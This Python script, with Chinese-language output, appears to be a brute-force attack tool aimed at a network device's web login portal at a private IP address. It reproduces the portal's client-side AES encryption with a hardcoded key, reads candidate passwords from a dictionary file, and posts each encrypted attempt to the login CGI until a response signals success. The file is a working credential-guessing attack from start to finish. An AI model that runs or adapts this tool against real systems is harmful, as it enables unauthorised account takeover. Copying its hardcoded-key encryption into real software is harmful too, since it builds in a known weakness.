import os
import base64
import random
import string
from Cryptodome.Cipher import AES

AES_KEY = b'root%$#@!1234567'

def get_rand_iv():
    chars = string.ascii_letters + string.digits
    return ''.join(random.choice(chars) for _ in range(16))

def aes_encrypt(plaintext):
    iv_str = get_rand_iv()
    iv = iv_str.encode('latin-1')
    
    cipher = AES.new(AES_KEY, AES.MODE_CBC, iv)
    plaintext_bytes = plaintext.encode('utf-8')
    
    padding_length = 16 - (len(plaintext_bytes) % 16)
    if padding_length == 0:
        padding_length = 16
    padded_data = plaintext_bytes + bytes(padding_length)
    
    ciphertext = cipher.encrypt(padded_data)
    
    ciphertext_base64 = base64.b64encode(ciphertext).decode('latin-1')
    return ciphertext_base64 + iv_str

def aes_decrypt(ciphertext_with_iv):
    iv = ciphertext_with_iv[-16:].encode('latin-1')
    ciphertext_base64 = ciphertext_with_iv[:-16]
    
    ciphertext = base64.b64decode(ciphertext_base64)
    
    cipher = AES.new(AES_KEY, AES.MODE_CBC, iv)
    decrypted = cipher.decrypt(ciphertext)
    
    plaintext = decrypted.rstrip(b'\x00')
    return plaintext.decode('utf-8')

if __name__ == "__main__":
    import sys
    import requests
    
    target_url = "http://192.168.255.4:8008/portal.cgi"
    username = input("用户名: ").strip()
    dict_file = input("密码字典文件: ").strip()
    
    if not os.path.exists(dict_file):
        print("错误: 字典文件不存在")
        sys.exit(1)
    
    print(f"\n开始暴力破解...")
    print(f"目标: {target_url}")
    print(f"用户名: {username}")
    print(f"字典: {dict_file}")
    print("-" * 50)
    
    headers = {
        'Host': target_url.split('/')[2],
        'Content-Type': 'application/x-www-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
    }
    
    enc_username = aes_encrypt(username)
    
    success = False
    with open(dict_file, 'r', encoding='utf-8') as f:
        for i, line in enumerate(f, 1):
            password = line.strip()
            if not password or password.startswith('#'):
                continue
            
            enc_password = aes_encrypt(password)
            
            data = f'username={enc_username}&password={enc_password}&uplcyid=null&language=0&submit=submit'
            
            try:
                resp = requests.post(target_url, headers=headers, data=data, timeout=10)
                
                # 设置正确的编码以支持中文
                resp.encoding = resp.apparent_encoding
                
                if '0#' not in resp.text and resp.text.strip():
                    print(f"[+] 尝试 {i}: {password} -> 成功!")
                    print(f"    返回内容: {resp.text}")
                    success = True
                    break
                else:
                    print(f"[-] 第 {i} 次尝试: {password} -> 失败")
                    print(f"    返回内容: {resp.text}")
            except Exception as e:
                print(f"[!] 尝试 {i}: {password} -> 请求错误: {e}")
                continue
    
    if not success:
        print("\n暴力破解完成，未找到正确密码")